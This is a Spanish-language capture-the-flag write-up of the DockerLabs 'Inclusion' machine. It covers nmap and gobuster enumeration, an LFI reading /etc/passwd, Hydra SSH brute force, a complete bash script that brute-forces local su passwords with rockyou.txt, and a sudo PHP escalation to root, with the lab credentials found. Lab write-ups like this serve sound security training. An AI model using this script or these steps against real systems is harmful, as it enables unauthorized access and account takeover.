# Inclusion (DockerLabs)

La máquina Inclusion de DockerLabs es de nivel medium y hemos practicado las siguientes técnicas:

1. Enumeración de directorios ocultos con `gobuster`.
2. Explotación `LFI` (Local File Inclusion)
3. Ataque de fuerza bruta con `Hydra` a `SSH`
4. Transferencia de archivos a la máquina víctima usando `scp`
5. Ataque de fuerza bruta a `sudo` con un script de `bash`.
6. Escalada de privilegios con `sudo` y `PHP`

## Enumeración

Para empezar la enumeración lo haremos con un escaneo de puertos abiertos, versiones y posibles vulnerabilidades con nmap.

```perl
# Nmap 7.95 scan initiated Mon Mar 31 14:55:47 2025 as: /usr/lib/nmap/nmap -p- --open -sVC --min-rate 3000 -n -Pn -oN escaneo 172.17.0.2
Nmap scan report for 172.17.0.2
Host is up (0.0000030s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey: 
|   256 03:cf:72:54:de:54:ae:cd:2a:16:58:6b:8a:f5:52:dc (ECDSA)
|_  256 13:bb:c2:12:f5:97:30:a1:49:c7:f9:d0:ba:d0:5e:f7 (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
|_http-server-header: Apache/2.4.57 (Debian)
|_http-title: Apache2 Debian Default Page: It works
MAC Address: 02:42:AC:11:00:02 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Mar 31 14:55:55 2025 -- 1 IP address (1 host up) scanned in 7.31 seconds
```

Puertos abiertos:

22/tcp → SSH (OpenSSH 9.2p1, Debian)

80/tcp → HTTP (Apache 2.4.57, Debian), parece que la web es una pagina de aApache por defecto.

### Reconocimiento web

Vamos al navegador a ver lo que hay.

![web1.png](images/web1.png)

Nada interesante por aquí así que hacemos una enumeración de directorios ocultos con `gobuster`. 

Encontramos un directorio interesante llamado `/shop`

![web2ç.png](images/web2.png)

En este caso lo interesante , lo vemos en la parte inferior de la pagina que nos muestra un error.

![error.png](images/error.png)

## Explotación LFI (Local life inclusion)

Parece que se esta intentando obtener el valor del parámetro archivo de la `URL`.

Intentamos un `LFI`  con el parámetro archivo para probar de leer `/etc/passwd`, nos funciona.

![etcpass.png](images/etcpass.png)

Ahora ya disponemos de dos usuarios del servidor llamados `manchi` y `seller`

## Fuerza bruta con Hydra

Intentaremos sacar sus passwords de `SSH` con fuerza bruta con `hydra.`

Solo conseguimos el password de `manchi:lovely.`

![hydra.png](images/hydra.png)

Nos conectaremos por `SSH` como `manchi.`

![ssh.png](images/ssh.png)

## Fuerza bruta a sudo

Después de un reconocimiento exhaustivo de todo el servidor nos damos cuenta que nos es imposible escalar privilegios tanto con `sudo` como con binarios `SUID`, nada de tareas programadas, ni existen `capabilities` ni archivos que contengan ninguna información. 

Finalmente después de investigar un poco encontramos un script hecho en bash para realizar fuerza bruta a un usuario en sistemas Linux.

https://github.com/Maalfer/Sudo_BruteForce

Pero para realizar este ataque necesitaremos llevarnos el diccionario `rockyou.txt` a la maquina, lo haremos via `SSH` con `scp`

![scp.png](images/scp.png)

![rock.png](images/rock.png)

También necesitamos el script así que como no disponemos ni de `wget` ni `curl` para traerlo al servidor, lo crearemos con `nano` y le daremos permisos de ejecución. 

`chmod +x brute_force.sh` 

```bash
#!/bin/bash

# Función que se ejecutará en caso de que el usuario no proporcione 2 argumentos.
mostrar_ayuda() {
    echo -e "\e[1;33mUso: $0 USUARIO DICCIONARIO"
    echo -e "\e[1;31mSe deben especificar tanto el nombre de usuario como el archivo de diccionario.\e[0m"
    exit 1
}

# Para imprimir un sencillo banner en alguna parte del script.
imprimir_banner() {
    echo -e "\e[1;34m"  # Cambiar el texto a color azul brillante
    echo "******************************"
    echo "*     BruteForce SU         *"
    echo "******************************"
    echo -e "\e[0m"  # Restablecer los colores a los valores predeterminados
}

# Llamamos a esta función desde el trap finalizar SIGINT (En caso de que el usuario presione control + c para salir)
finalizar() {
    echo -e "\e[1;31m\nFinalizando el script\e[0m"
    exit
}

trap finalizar SIGINT

usuario=$1
diccionario=$2

# Variable especial $# para comprobar el número de parámetros introducido. En caso de no ser 2, se imprimen las instrucciones.
if [[ $# != 2 ]]; then
    mostrar_ayuda
fi

# Imprimimos el banner al momento de realizar el ataque.
imprimir_banner

# Bucle while que lee línea a línea el contenido de la variable $diccionario, que a su vez esta variable recibe el diccionario como parámetro.
while IFS= read -r password; do
    echo "Probando contraseña: $password"
    if timeout 0.1 bash -c "echo '$password' | su $usuario -c 'echo Hello'" > /dev/null 2>&1; then
        clear
        echo -e "\e[1;32mContraseña encontrada para el usuario $usuario: $password\e[0m"
        break
    fi
done < "$diccionario"
```

Ahora ya podemos ejecutarlo.

```bash
bash brute_force.sh seller rockyou.txt
```

Nos consigue el password de `seller:qwerty` (Password super seguro).

![passeller.png](images/passeller.png)

## Escalada a root (Explotacion sudo PHP)

Ya como usuario `seller` tenemos la posibilidad de ejecutar el comando `sudo -l` que nos brinda la posibilidad de convertirnos en root aprovechando  `PHP`.

![sudolseller.png](images/sudolseller.png)

Para ello lo que haremos es crear una variable que nos abra una sesión en bash y ejecutar la variable con `php -r` para que nos otorgue la sesión como `root`

Lo ejecutamos y ya somos root, máquina powneada!.

![root.png](images/root.png)